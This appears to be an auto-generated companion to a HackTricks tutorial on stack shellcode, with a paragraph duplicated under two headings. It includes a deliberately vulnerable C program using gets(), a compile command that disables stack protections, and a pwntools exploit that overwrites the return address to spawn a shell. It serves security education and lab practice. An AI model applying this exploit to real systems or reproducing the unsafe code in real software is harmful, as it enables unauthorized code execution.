# Stack Shellcode

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A3786FD243779BE5`
> Repository: shishirsub10/hacktricks
> Original path: binary-exploitation/stack-overflow/stack-shellcode/README.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/binary-exploitation/stack-overflow/stack-shellcode/README.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** Unknown
**Difficulty:** 

## Description

Stack shellcode is a technique used in binary exploitation where an attacker writes shellcode to a vulnerable program's stack and then modifies the Instruction Pointer (IP) or Extended Instruction Pointer (EIP) to point to the location of this shellcode, causing it to execute. This is a classic method used to gain unauthorized access or execute arbitrary commands on a target system. Here's a breakdown of the process, including a simple C example and how you might write a corresponding exploit using Python with pwntools.

## Concept

Stack shellcode is a technique used in binary exploitation where an attacker writes shellcode to a vulnerable program's stack and then modifies the Instruction Pointer (IP) or Extended Instruction Pointer (EIP) to point to the location of this shellcode, causing it to execute. This is a classic method used to gain unauthorized access or execute arbitrary commands on a target system. Here's a breakdown of the process, including a simple C example and how you might write a corresponding exploit using Python with pwntools.

## Objective

Reproduce the documented solution for Stack Shellcode and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- C Example: A Vulnerable Program
- Compilation
- Python Exploit using Pwntools

## Tools

python, pwntools

## Phases

### analysis: C Example: A Vulnerable Program

Let's start with a simple example of a vulnerable C program: This program is vulnerable to a buffer overflow due to the use of the gets() function.

```c
#include 
#include 

void vulnerable_function() {
    char buffer[64];
    gets(buffer); // Unsafe function that does not check for buffer overflow
}

int main() {
    vulnerable_function();
    printf("Returned safely\n");
    return 0;
}
```

### analysis: Compilation

To compile this program while disabling various protections (to simulate a vulnerable environment), you can use the following command: fno-stack-protector: Disables stack protection. z execstack: Makes the stack executable, which is necessary for executing shellcode stored on the stack. no-pie: Disables Position Independent Executable, making it easier to predict the memory address where our shellcode will be located. m32: Compiles the program as a 32-bit executable, often used for simplicity in

```bash
gcc -m32 -fno-stack-protector -z execstack -no-pie -o vulnerable vulnerable.c
```

### exploitation: Python Exploit using Pwntools

Here's how you could write an exploit in Python using pwntools to perform a ret2shellcode attack: This script constructs a payload consisting of a NOP slide, the shellcode, and then overwrites the EIP with the address pointing to the NOP slide, ensuring the shellcode gets executed. The NOP slide (asm('nop')) is used to increase the chance that execution will "slide" into our shellcode regardless of the exact address. Adjust the p32() argument to the starting address of your buffer plus an offset

```python
from pwn import *

# Set up the process and context
binary_path = './vulnerable'
p = process(binary_path)
context.binary = binary_path
context.arch = 'i386' # Specify the architecture

# Generate the shellcode
shellcode = asm(shellcraft.sh()) # Using pwntools to generate shellcode for opening a shell

# Find the offset to EIP
offset = cyclic_find(0x6161616c) # Assuming 0x6161616c is the value found in EIP after a crash

# Prepare the payload
# The NOP slide helps to ensure that the execution flow hits the shellcode.
nop_slide = asm('nop') * (offset - len(shellcode))
payload = nop_slide + shellcode
payload += b'A' * (offset - len(payload))  # Adjust the payload size to exactly fill the buffer and overwrite EIP
payload += p32(0xffffcfb4) # Supossing 0xffffcfb4 will be inside NOP slide

# Send the payload
p.sendline(payload)
p.interactive()
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `binary-exploitation/stack-overflow/stack-shellcode/README.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/binary-exploitation/stack-overflow/stack-shellcode/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
